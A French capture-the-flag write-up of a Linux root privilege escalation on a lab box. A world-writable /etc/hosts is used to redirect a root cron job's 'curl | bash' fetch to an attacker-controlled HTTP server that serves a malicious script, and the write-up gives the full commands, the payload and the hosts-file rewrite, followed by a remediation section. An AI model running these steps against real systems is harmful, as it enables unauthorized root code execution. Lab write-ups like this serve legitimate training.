# Woodlands — Partie 2 (Privesc root)

- **Catégorie :** Privilege Escalation (Linux)
- **Difficulté :** hard (2000 pts)
- **Cible :** `woodlands.epi` (IP dynamique — ex. `10.10.0.8`) — thème du jeu de plateau *Root* (Marquise de Cat vs Woodland Alliance)
- **Point de départ :** accès SSH en tant que `marquise` (obtenu en partie 1)
- **Objectif :** récupérer le `root.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Accès SSH marquise (partie 1)
  └─> Énumération privesc (sudo -l, SUID, capabilities, cron)
        └─> Découverte cron root : curl -s http://woodlands-watcher.epi/checkup.sh | bash (toutes les minutes)
              └─> woodlands-watcher.epi résout vers 127.0.0.1 dans /etc/hosts
                    └─> DÉCOUVERTE CLÉ : /etc/hosts est world-writable (-rw-rw-rw-)
                          └─> DNS hijacking : repointer woodlands-watcher.epi vers l'IP de l'attaquant (Kali)
                                └─> Serveur HTTP malveillant sur Kali servant un checkup.sh piégé
                                      └─> Le cron root exécute NOTRE script → RCE root
                                            └─> Copie de /root/root.txt vers /tmp (lisible) → root.txt  🏁
```

---

## Techniques utilisées

- Énumération post-exploitation Linux (sudo, SUID/SGID, capabilities, tâches cron)
- Analyse de tâches cron privilégiées (`/etc/crontab`, `/etc/cron.d/`)
- Identification d'un fichier de configuration sensible en écriture (`/etc/hosts` world-writable)
- Détournement de résolution DNS locale (DNS hijacking via `/etc/hosts`)
- Mise en place d'un serveur HTTP malveillant pour distribuer un payload
- Exécution de code arbitraire en tant que root via `curl | bash` non sécurisé
- Contournement de `sed -i` (dossier parent non-writable) par réécriture Python directe

## Outils utilisés

`ssh`, `find`, `getcap`, `python3` (`http.server` + réécriture de fichier), `curl`, `cat`, `sed`

---

## 0. Contexte — reprise d'accès après reboot

La box ayant été éteinte entre les deux challenges, l'**IP a changé** (`10.10.0.26` → `10.10.0.8`) et le `/etc/hosts` local (côté Kali) avait perdu son entrée. Séquence de reprise :

```bash
# Rajouter l'entrée vhost avec la NOUVELLE IP
echo "10.10.0.8 woodlands.epi" | sudo tee -a /etc/hosts

# Re-télécharger la clé SSH (elle vit dans /tmp qui se vide au reboot)
curl -s -H "X-Forwarded-For: 127.1" \
  "http://woodlands.epi/join.php?download=rsa" -o /tmp/id_rsa

# Re-déchiffrer la clé (bypass bug OpenSSL 3.6 — cf. partie 1)
python3 << 'EOF'
from cryptography.hazmat.primitives.serialization import (
    load_ssh_private_key, NoEncryption, PrivateFormat, Encoding
)
with open("/tmp/id_rsa","rb") as f:
    k = load_ssh_private_key(f.read(), b"rebels")
pem = k.private_bytes(Encoding.PEM, PrivateFormat.OpenSSH, NoEncryption())
open("/tmp/id_rsa_clean","wb").write(pem)
EOF
chmod 600 /tmp/id_rsa_clean

# Connexion
ssh -i /tmp/id_rsa_clean -o StrictHostKeyChecking=no marquise@10.10.0.8
```

> **Leçon :** sur un CTF, l'IP et les artefacts stockés en `/tmp` ne survivent pas à un reboot. Toujours re-vérifier `/etc/hosts` (côté attaquant) et re-générer la clé avant de recommencer.

---

## 1. Énumération privesc

Une fois connecté en `marquise` (uid=1000, aucun groupe privilégié), on déroule l'énumération classique.

```bash
sudo -l                              # → demande un mot de passe qu'on n'a pas : dead-end
find / -perm -4000 2>/dev/null       # SUID
getcap -r / 2>/dev/null              # capabilities
cat /etc/crontab                     # tâches cron système
ls -la /etc/cron.d/ 2>/dev/null
```

### Résultats

```
# SUID → binaires standards, rien d'exploitable directement
/usr/bin/mount /usr/bin/passwd /usr/bin/umount /usr/bin/chfn
/usr/bin/gpasswd /usr/bin/newgrp /usr/bin/su /usr/bin/chsh
/usr/bin/sudo /usr/lib/openssh/ssh-keysign /usr/sbin/exim4 ...

# getcap → (vide)

# /etc/crontab → la pépite :
* * * * * root curl -s http://woodlands-watcher.epi/checkup.sh | bash
```

**Analyse :** aucun SUID/capability exploitable, `sudo` verrouillé par mot de passe. Mais le crontab contient une ligne **en or** : **toutes les minutes**, `root` télécharge un script via HTTP depuis `woodlands-watcher.epi` et le **pipe directement dans `bash`**. Si on contrôle la réponse de cette URL → **exécution de code en tant que root**.

**Technique :** énumération systématique des tâches cron privilégiées.

---

## 2. Analyse de la cible du cron

Où pointe `woodlands-watcher.epi` ? Et le fichier est-il servi localement ?

```bash
cat /etc/hosts | grep watcher
# 127.0.0.1       woodlands-watcher.epi
```

Le domaine résout vers **`127.0.0.1`** : le serveur web servant `checkup.sh` tourne **en local sur la box**. On regarde le vhost Apache correspondant :

```bash
cat /etc/apache2/sites-enabled/002-woodlands-watcher.conf
ls -la /var/www/
```

```
DocumentRoot /var/www/watcher
...
drwx------ 1 root     root     4096  watcher      ← illisible/non-writable
```

**Analyse :** le `DocumentRoot` `/var/www/watcher` appartient à `root` en `drwx------` — impossible d'y écrire pour modifier `checkup.sh` sur place. Il faut trouver un autre angle : **détourner la résolution DNS** plutôt que d'éditer le fichier servi.

---

## 3. Découverte clé — `/etc/hosts` world-writable

On cherche tout ce qui est modifiable par `marquise` :

```bash
find / -writable -not -path "/proc/*" -not -path "/sys/*" -not -path "/dev/*" 2>/dev/null \
  | grep -v "/tmp\|/run\|/home/marquise"
```

```
/var/lib/php/sessions
/var/lock
/etc/hosts                 🎯
/usr/lib/systemd/system/*.service (quelques unités)
```

```bash
ls -la /etc/hosts
# -rw-rw-rw- 1 root root 236 Sep 16 16:56 /etc/hosts
```

🎯 **`/etc/hosts` est en `-rw-rw-rw-` (world-writable).** C'est la faille de configuration qui débloque tout.

**Idée d'exploitation :** puisque `woodlands-watcher.epi` est résolu **via `/etc/hosts`**, et que le cron root fait un `curl | bash` vers ce nom, il suffit de **repointer ce domaine vers notre machine attaquante** et d'y servir un `checkup.sh` malveillant. Le cron root exécutera alors notre code.

**Technique :** identification d'un fichier de configuration sensible en écriture → DNS hijacking.

---

## 4. Mise en place du serveur malveillant (côté Kali)

Sur la machine attaquante, on récupère d'abord son IP VPN :

```bash
ip a show tun0 | grep "inet "
# → 10.8.0.241 (IP de l'attaquant sur le réseau CTF)
```

On prépare le payload et un serveur HTTP sur le **port 80** (le cron appelle en HTTP standard) :

```bash
mkdir -p /tmp/watcher
cat > /tmp/watcher/checkup.sh << 'EOF'
#!/bin/bash
ls /root/ > /tmp/root_ls.txt      # au cas où le flag a un autre nom
chmod 777 /tmp/root_ls.txt
cp /root/root.txt /tmp/root.txt   # copie du flag dans un endroit lisible
chmod 777 /tmp/root.txt
EOF

cd /tmp/watcher
sudo python3 -m http.server 80
# Serving HTTP on 0.0.0.0 port 80 ...
```

**Analyse :** le script s'exécutant en tant que root, il peut lire `/root/root.txt` (normalement inaccessible à `marquise`) et le recopier dans `/tmp` avec des droits larges pour qu'on puisse le lire.

---

## 5. Détournement DNS sur la box

Il faut réécrire l'entrée `woodlands-watcher.epi` dans `/etc/hosts` de la box pour la faire pointer vers Kali.

### Piège : `sed -i` échoue

```bash
sed -i 's/127.0.0.1\(.*woodlands-watcher\)/10.8.0.241\1/' /etc/hosts
# sed: couldn't open temporary file /etc/sedXXXX: Permission denied
```

**Explication :** `sed -i` crée un fichier temporaire **dans le dossier parent** (`/etc/`) puis le renomme. Or `/etc/` n'est **pas** writable — seul le fichier `/etc/hosts` l'est. `sed -i` est donc inutilisable ici.

### Solution : réécriture directe en Python

Python ouvre et réécrit le fichier **en place**, sans passer par un temporaire dans `/etc/` :

```bash
python3 -c "
content = open('/etc/hosts', 'r').read()
content = content.replace('127.0.0.1       woodlands-watcher.epi', '10.8.0.241      woodlands-watcher.epi')
open('/etc/hosts', 'w').write(content)
"
cat /etc/hosts | grep watcher
# 10.8.0.241      woodlands-watcher.epi   ✅
```

**Technique :** contournement de la contrainte d'écriture atomique de `sed` par une réécriture applicative directe (le fichier est writable, pas son dossier).

---

## 6. Validation de la connectivité

Avant d'attendre le cron, on vérifie que la box atteint bien notre serveur :

```bash
curl -v http://woodlands-watcher.epi/checkup.sh
```

```
* IPv4: 10.8.0.241
* Connected to woodlands-watcher.epi (10.8.0.241) port 80
< HTTP/1.0 200 OK
< Server: SimpleHTTP/0.6 Python/3.13.12
#!/bin/bash
cp /root/root.txt /tmp/root.txt
...
```

Côté Kali, les logs du serveur confirment les hits (dont ceux du cron toutes les minutes) :

```
10.8.0.1 - - [16/Sep/2026 19:08:01] "GET /checkup.sh HTTP/1.1" 200 -
10.8.0.1 - - [16/Sep/2026 19:08:46] "GET /checkup.sh HTTP/1.1" 200 -
```

**Analyse :** la box résout désormais `woodlands-watcher.epi` → `10.8.0.241`, télécharge notre `checkup.sh` et le renvoie bien. Il ne reste qu'à attendre le prochain déclenchement du cron root (< 1 min).

---

## 7. Récupération du flag

Après le passage du cron (au top de la minute suivante) :

```bash
ls -la /tmp/root.txt
# -rw-r--r-- 1 root root 36 Sep 16 17:09 /tmp/root.txt   ← créé par root !
cat /tmp/root.txt
```

```
EPI{********}
```

🏁 **Challenge 2 validé — accès root confirmé.** Le fichier appartient à `root` (preuve que notre payload a bien tourné avec les privilèges root via le cron).

---

## Remédiations (bonnes pratiques défensives)

- **`/etc/hosts` world-writable** : c'est la faille racine. Ce fichier doit être `-rw-r--r-- root:root` (644). Un fichier de résolution de noms modifiable par un utilisateur non privilégié permet le détournement de tout trafic sortant basé sur un nom d'hôte. Auditer les permissions des fichiers sensibles de `/etc` (`find /etc -perm -o+w`).
- **`curl | bash` en tant que root dans un cron** : ne jamais piper le résultat d'un téléchargement réseau directement dans un shell, surtout en root. Si un script distant est indispensable : le récupérer, **vérifier son intégrité** (hash/signature GPG épinglé), puis l'exécuter. Idéalement, embarquer le script localement en lecture seule (`root:root`, 700) plutôt que de le télécharger.
- **Résolution par nom pour une tâche privilégiée** : préférer une IP fixe et de confiance (voire `127.0.0.1` littéral) plutôt qu'un nom d'hôte résolu via `/etc/hosts` modifiable. Coupler avec du HTTPS et une validation de certificat.
- **Cloisonnement des tâches cron** : cette tâche de « checkup » n'a probablement pas besoin des privilèges root. Appliquer le moindre privilège (exécuter sous un compte de service dédié, sans accès à `/root`).
- **Surveillance d'intégrité** : un outil type AIDE/Tripwire aurait alerté sur la modification de `/etc/hosts`. Activer l'audit (`auditd`) sur les fichiers critiques de `/etc`.
- **Segmentation réseau** : le fait que la box puisse joindre librement une IP arbitraire de l'attaquant sur le port 80 facilite l'attaque. Restreindre l'egress (pare-feu sortant) aux seules destinations légitimes.

---

## Récapitulatif des deux parties

| Étape | Faille | Résultat |
|-------|--------|----------|
| Partie 1 | Bypass `filter_var` via `X-Forwarded-For: 127.1` + clé SSH exposée + passphrase faible (`rebels`) | Accès `marquise` (user.txt) |
| Partie 2 | `/etc/hosts` world-writable + cron root `curl \| bash` sur nom d'hôte détournable | Accès `root` (root.txt) |

**Flag final :** `EPI{********}`
